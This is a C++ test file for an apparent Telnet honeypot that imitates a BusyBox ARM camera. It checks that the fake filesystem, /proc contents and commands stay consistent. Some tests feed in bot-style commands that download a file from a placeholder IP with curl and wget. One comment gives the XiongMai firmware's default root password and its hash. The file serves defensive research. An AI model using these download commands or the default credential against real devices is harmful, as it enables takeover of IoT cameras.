// The camera behind the Telnet persona: its files, the applets its BusyBox
// was built with, and the commands, which must all tell the same story.
//
// A bot on port 23 reads /proc/cpuinfo and the ELF header of /bin/echo to
// choose a binary, `which` and `command -v` to choose a downloader, and
// /proc/mounts to choose a directory. A device whose answers disagree, or
// that leaks the Ubuntu host the sensor runs on, is a honeypot.

#include <arapuca/ssh/shell.hpp>
#include <arapuca/ssh/vfs.hpp>
#include <arapuca/telnet/busybox.hpp>

#include <gtest/gtest.h>

#include <array>
#include <cstdint>
#include <initializer_list>
#include <set>
#include <sstream>
#include <string>
#include <utility>
#include <vector>

namespace {

using arapuca::ssh::CommandRegistry;
using arapuca::ssh::Persona;
using arapuca::ssh::Shell;
using arapuca::ssh::ShellContext;
using arapuca::ssh::Vfs;

const CommandRegistry& registry() {
    static const CommandRegistry kRegistry = arapuca::telnet::busybox_registry();
    return kRegistry;
}

Vfs device_files() {
    return Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/telnet_filesystem.yaml");
}

Shell make() {
    ShellContext context;
    context.persona = Persona::Busybox;
    context.cwd = "/";
    context.hostname = "LocalHost";
    context.local_port = 23;
    context.client_address = "203.0.113.7";
    context.client_port = 40000;
    context.vfs = device_files();
    return {registry(), std::move(context)};
}

std::string run(Shell& shell, const std::string& line) {
    const auto result = shell.execute(line);
    return result.output + result.error;
}

std::vector<std::string> lines_of(const std::string& text) {
    std::vector<std::string> out;
    std::istringstream in(text);
    for (std::string line; std::getline(in, line);) {
        out.push_back(line);
    }
    return out;
}

/// Every path in the tree, links included and not followed.
std::vector<std::string> all_paths(const Vfs& vfs) {
    std::vector<std::string> out;
    std::vector<std::string> pending = {"/"};
    while (!pending.empty()) {
        const std::string dir = pending.back();
        pending.pop_back();
        for (const auto& name : vfs.list(dir)) {
            std::string path = (dir == "/" ? "" : dir) + "/" + name;
            const auto* node = vfs.find_link(path);
            if (node != nullptr && node->is_directory) {
                pending.push_back(path);
            }
            out.push_back(std::move(path));
        }
    }
    return out;
}

/// What is wrong with the ELF header of the program at `path`, if anything:
/// it must be a 32-bit little-endian ARM EABI5 file.
std::string arm_header_problem(const Vfs& files, const std::string& path) {
    const auto* node = files.find(path);
    if (node == nullptr || node->content.size() < 52) {
        return path + ": missing or short";
    }
    const std::string& bytes = node->content;
    const bool arm = bytes.starts_with(
                         "\x7f"
                         "ELF") &&
                     bytes[4] == 1 && bytes[5] == 1 && bytes[18] == 0x28 && bytes[39] == 0x05;
    return arm ? std::string() : path + ": not an ARM EABI5 header";
}

/// The names in `names` whose run does not end in ash's "not found".
std::vector<std::string> names_that_run(Shell& shell, std::initializer_list<const char*> names) {
    std::vector<std::string> out;
    for (const char* name : names) {
        std::string line = name;
        line += " true; echo $?";
        std::string expected = "-sh: ";
        expected += name;
        expected += ": not found\n127\n";
        if (run(shell, line) != expected) {
            out.emplace_back(name);
        }
    }
    return out;
}

/// The names in `names` that `which` finds or that run.
std::vector<std::string> names_found(Shell& shell, std::initializer_list<const char*> names) {
    std::vector<std::string> out;
    for (const char* name : names) {
        std::string which = "which ";
        which += name;
        which += "; echo $?";
        std::string bare = name;
        bare += " >/dev/null 2>&1; echo $?";
        if (run(shell, which) != "1\n" || run(shell, bare) != "127\n") {
            out.emplace_back(name);
        }
    }
    return out;
}

/// The problems of one ELF file's header against its own size.
std::string header_size_problem(const std::string& path, const arapuca::ssh::VfsNode& node) {
    const auto byte = [&](std::size_t i) {
        return static_cast<std::uint32_t>(static_cast<unsigned char>(node.content.at(i)));
    };
    const std::uint32_t type = byte(16);
    const std::uint32_t shoff = byte(32) | byte(33) << 8U | byte(34) << 16U | byte(35) << 24U;
    const std::uint32_t shnum = byte(48);
    if (type != (path.find(".so") != std::string::npos ? 3U : 2U)) {
        return path + ": wrong e_type";
    }
    if (shoff + shnum * 40U != node.size()) {
        return path + ": section table does not end the file";
    }
    return {};
}

TEST(TelnetDevice, EveryAppletIsALinkWhereBusyboxInstallsIt) {
    auto shell = make();
    const Vfs files = device_files();
    std::set<std::string> listed;
    for (const auto& entry : lines_of(run(shell, "busybox --list-full"))) {
        const std::string path = "/" + entry;
        listed.insert(path);
        EXPECT_EQ(files.canonical(path, true), "/bin/busybox") << path;
        EXPECT_TRUE(registry().is_applet(path.substr(path.rfind('/') + 1))) << path;
    }
    // And no link to the binary that the binary does not list.
    for (const auto& path : all_paths(files)) {
        const auto* node = files.find_link(path);
        if (node != nullptr && node->is_link() && files.canonical(path, true) == "/bin/busybox") {
            EXPECT_TRUE(listed.contains(path)) << path;
        }
    }
}

TEST(TelnetDevice, ProgramsAreArmBinariesForTheCpuThatProcSays) {
    const Vfs files = device_files();
    for (const char* path : {"/bin/echo", "/bin/busybox", "/usr/bin/Sofia", "/lib/libc.so.0"}) {
        EXPECT_EQ(arm_header_problem(files, path), "");
    }
}

TEST(TelnetDevice, UnameAndProcAgreeOnCpuAndKernel) {
    auto shell = make();
    EXPECT_EQ(run(shell, "uname -m"), "armv5tejl\n");
    EXPECT_EQ(run(shell, "grep -c ARM926EJ-S /proc/cpuinfo"), "1\n");
    EXPECT_EQ(run(shell, "grep -c ^processor /proc/cpuinfo"), "0\n");  // 3.4, one core
    // uname and /proc/version name the same kernel build.
    EXPECT_EQ(run(shell, "uname -r"), "3.4.35\n");
    const std::string version = run(shell, "cat /proc/version");
    EXPECT_NE(version.find("Linux version 3.4.35 "), std::string::npos);
    const std::string build = run(shell, "uname -v");
    EXPECT_NE(version.find(build.substr(0, build.size() - 1) + "\n"), std::string::npos);
}

TEST(TelnetDevice, WhichFindsWhatRunsAndNothingElse) {
    auto shell = make();
    EXPECT_EQ(run(shell, "which ls wget; echo $?"), "/bin/ls\n/usr/bin/wget\n0\n");
    EXPECT_EQ(run(shell, "which python3 perl gcc; echo $?"), "1\n");
    EXPECT_EQ(run(shell, "command -v wget; command -v python3; echo $?"), "/usr/bin/wget\n127\n");
    EXPECT_EQ(run(shell, "type ls"), "ls is /bin/ls\n");
    EXPECT_EQ(run(shell, "python3 -V; echo $?"), "-sh: python3: not found\n127\n");
    EXPECT_EQ(run(shell, "/usr/bin/python3; echo $?"), "-sh: /usr/bin/python3: not found\n127\n");
    // Ubuntu tools the shell answers elsewhere are not on the camera.
    EXPECT_EQ(
        names_found(shell, {"lscpu", "nproc", "sudo", "apt", "systemctl", "base64", "hexdump"}),
        std::vector<std::string>{});
    // curl is a file on this firmware, so it runs and its download is seen.
    EXPECT_EQ(run(shell, "which curl"), "/usr/bin/curl\n");
    EXPECT_EQ(shell.execute("curl -o /tmp/x http://192.0.2.1/x").urls.size(), 1U);
}

TEST(TelnetDevice, WhichFollowsTheSessionPath) {
    auto shell = make();
    EXPECT_EQ(run(shell, "PATH=/bin /usr/bin/which wget ls; echo $?"), "/bin/ls\n1\n");
    EXPECT_EQ(run(shell, "PATH=/bin; which; echo $?"), "-sh: which: not found\n127\n");
    EXPECT_EQ(run(shell, "PATH=/bin; wget; echo $?"), "-sh: wget: not found\n127\n");
    EXPECT_EQ(run(shell, "PATH=/usr/sbin:/usr/bin:/sbin:/bin; which -a sh"), "/bin/sh\n");
}

TEST(TelnetDevice, ARemovedProgramStopsRunning) {
    auto shell = make();
    EXPECT_EQ(run(shell, "rm /usr/bin/wget; which wget; wget; echo $?"),
              "-sh: wget: not found\n127\n");
}

TEST(TelnetDevice, ALinkToBusyboxRunsTheAppletItIsNamedAfter) {
    auto shell = make();
    EXPECT_EQ(run(shell, "ln -s /bin/busybox /tmp/echo; /tmp/echo hi"), "hi\n");
    EXPECT_EQ(run(shell, "ln -s /bin/busybox /tmp/foo; /tmp/foo; echo $?"),
              "foo: applet not found\n127\n");
    // busybox NAME runs only what the binary was built with.
    EXPECT_EQ(run(shell, "busybox curl; echo $?"), "curl: applet not found\n127\n");
    EXPECT_EQ(run(shell, "busybox echo ok"), "ok\n");
}

TEST(TelnetDevice, OnlyAsh119BuiltinsRunWithoutAFile) {
    auto shell = make();
    EXPECT_EQ(
        names_that_run(shell, {"xargs", "nohup", "timeout", "nice", "setsid", "usleep", "time"}),
        std::vector<std::string>{});
    EXPECT_EQ(run(shell, "type bash; echo $?"), "bash: not found\n127\n");
    EXPECT_EQ(run(shell, "command -v bash; echo $?"), "127\n");
    EXPECT_EQ(run(shell, "type echo cd"), "echo is a shell builtin\ncd is a shell builtin\n");
    // env and sh are programs: they run from their files and not without.
    EXPECT_EQ(run(shell, "env | grep -c ^PATH="), "1\n");
    EXPECT_EQ(run(shell, "PATH=/bin; env; echo $?"), "-sh: env: not found\n127\n");
    EXPECT_EQ(run(shell, "sh -c 'echo in'"), "in\n");
    EXPECT_EQ(run(shell, "PATH=/usr/bin; sh -c 'echo in'; echo $?"), "-sh: sh: not found\n127\n");
}

TEST(TelnetDevice, ACopyOfBusyboxActsAsBusybox) {
    auto shell = make();
    EXPECT_EQ(run(shell, "cp /bin/busybox /tmp/bb; /tmp/bb wget http://192.0.2.1/x; echo $?"),
              "bb: applet not found\n127\n");
    EXPECT_EQ(run(shell, "cp /bin/busybox /tmp/busybox2; /tmp/busybox2 echo hi"), "hi\n");
    EXPECT_EQ(run(shell, "cp /bin/busybox /tmp/wget; cd /tmp; ./wget >/dev/null 2>&1; echo $?"),
              "1\n");
    // Another program of the firmware is not BusyBox.
    EXPECT_EQ(run(shell, "/usr/bin/Sofia; echo $?"), "0\n");
}

TEST(TelnetDevice, LibrariesAreSharedObjectsAndHeadersFitTheFile) {
    const Vfs files = device_files();
    std::set<std::string> headers;
    std::vector<std::string> problems;
    for (const auto& path : all_paths(files)) {
        const auto* node = files.find_link(path);
        if (node == nullptr || node->is_link() ||
            !node->content.starts_with("\x7f"
                                       "ELF")) {
            continue;
        }
        if (auto problem = header_size_problem(path, *node); !problem.empty()) {
            problems.push_back(std::move(problem));
        }
        if (!headers.insert(node->content).second) {
            problems.push_back(path + ": looks like another file");
        }
    }
    EXPECT_EQ(problems, std::vector<std::string>{});
    EXPECT_GE(headers.size(), 10U);
}

TEST(TelnetDevice, AFileWithoutTheExecuteBitIsRefused) {
    auto shell = make();
    EXPECT_EQ(run(shell, "echo 'echo ran' > /tmp/y; PATH=/tmp:/bin; y; echo $?"),
              "-sh: y: Permission denied\n126\n");
    EXPECT_EQ(run(shell, "chmod +x /tmp/y; y"), "ran\n");
}

TEST(TelnetDevice, WhichWithoutAPathUsesTheBusyboxDefault) {
    auto shell = make();
    EXPECT_EQ(run(shell, "unset PATH; /usr/bin/which ifconfig wget"),
              "/sbin/ifconfig\n/usr/bin/wget\n");
}

TEST(TelnetDevice, ProcNetTcpIsTheCameraWithTheAttackerConnected) {
    auto shell = make();
    const std::string table = run(shell, "cat /proc/net/tcp");
    std::vector<std::string> missing;
    for (const char* port : {"00000000:0017 ",
                             "00000000:0050 ",
                             "00000000:022A ",
                             "00000000:8707 ",
                             "00000000:22C3 "}) {
        if (table.find(port) == std::string::npos) {
            missing.emplace_back(port);
        }
    }
    EXPECT_EQ(missing, std::vector<std::string>{});
    EXPECT_EQ(table.find(":0016 "), std::string::npos);  // no sshd on the camera
}

TEST(TelnetDevice, ProcNetTcpIsInKernelOrderWithEvenLines) {
    auto shell = make();
    const std::string table = run(shell, "cat /proc/net/tcp");
    // Listeners in hash bucket order (port & 31), then the connection.
    EXPECT_LT(table.find(":22C3 "), table.find(":8707 "));
    EXPECT_LT(table.find(":8707 "), table.find(":022A "));
    EXPECT_LT(table.find(":022A "), table.find(":0050 "));
    EXPECT_LT(table.find(":0050 "), table.find("00000000:0017 "));
    // 203.0.113.7:40000 talking to 192.168.1.10:23
    EXPECT_NE(table.find("0A01A8C0:0017 077100CB:9C40 01"), std::string::npos);
    std::set<std::size_t> widths;
    for (const auto& line : lines_of(table)) {
        widths.insert(line.size());
    }
    EXPECT_EQ(widths, std::set<std::size_t>{149});
}

TEST(TelnetDevice, ProcSelfStatusIsKernel34) {
    auto shell = make();
    const std::string status = run(shell, "cat /proc/self/status");
    EXPECT_NE(status.find("Name:\tcat\n"), std::string::npos);
    EXPECT_NE(status.find("CapBnd:\t0000000fffffffff\n"), std::string::npos);
    EXPECT_NE(status.find("Cpus_allowed_list:\t0\n"), std::string::npos);
    for (const char* later : {"Umask", "NSpid", "Seccomp", "Speculation", "THP_enabled"}) {
        EXPECT_EQ(status.find(later), std::string::npos) << later;
    }
}

TEST(TelnetDevice, MountsNameWritableDirectoriesThatAccept) {
    auto shell = make();
    const std::string mounts =
        run(shell, "grep -E ' (tmpfs|jffs2) rw' /proc/mounts | cut -d' ' -f2");
    EXPECT_EQ(mounts, "/dev\n/var\n/mnt/mtd\n");
    for (const auto& dir : lines_of(mounts)) {
        std::string line = "echo x > ";
        line += dir;
        line += "/.t && cat ";
        line += dir;
        line += "/.t";
        EXPECT_EQ(run(shell, line), "x\n") << dir;
    }
    EXPECT_EQ(run(shell, "echo y > /tmp/.t && cat /var/tmp/.t"), "y\n");  // /tmp is var/tmp
}

TEST(TelnetDevice, NothingOfTheUbuntuHostIsInTheFiles) {
    const Vfs files = device_files();
    const std::vector<std::string> paths = all_paths(files);
    ASSERT_GT(paths.size(), 100U);
    static constexpr std::array<const char*, 9> kHostWords = {
        "buntu", "x86_64", "systemd", "vda", "ens3", "postgres", "nginx", "deploy", "GNU/Linux"};
    for (const auto& path : paths) {
        const auto* node = files.find_link(path);
        ASSERT_NE(node, nullptr) << path;
        for (const char* word : kHostWords) {
            EXPECT_EQ(node->content.find(word), std::string::npos) << path << ": " << word;
        }
    }
}

TEST(TelnetDevice, PasswdHoldsTheFirmwareRootHash) {
    auto shell = make();
    // DES crypt of xc3511, the line every XiongMai firmware ships.
    EXPECT_EQ(run(shell, "cat /etc/passwd"), "root:absxcfbgXtb3o:0:0:root:/:/bin/sh\n");
}

}  // namespace
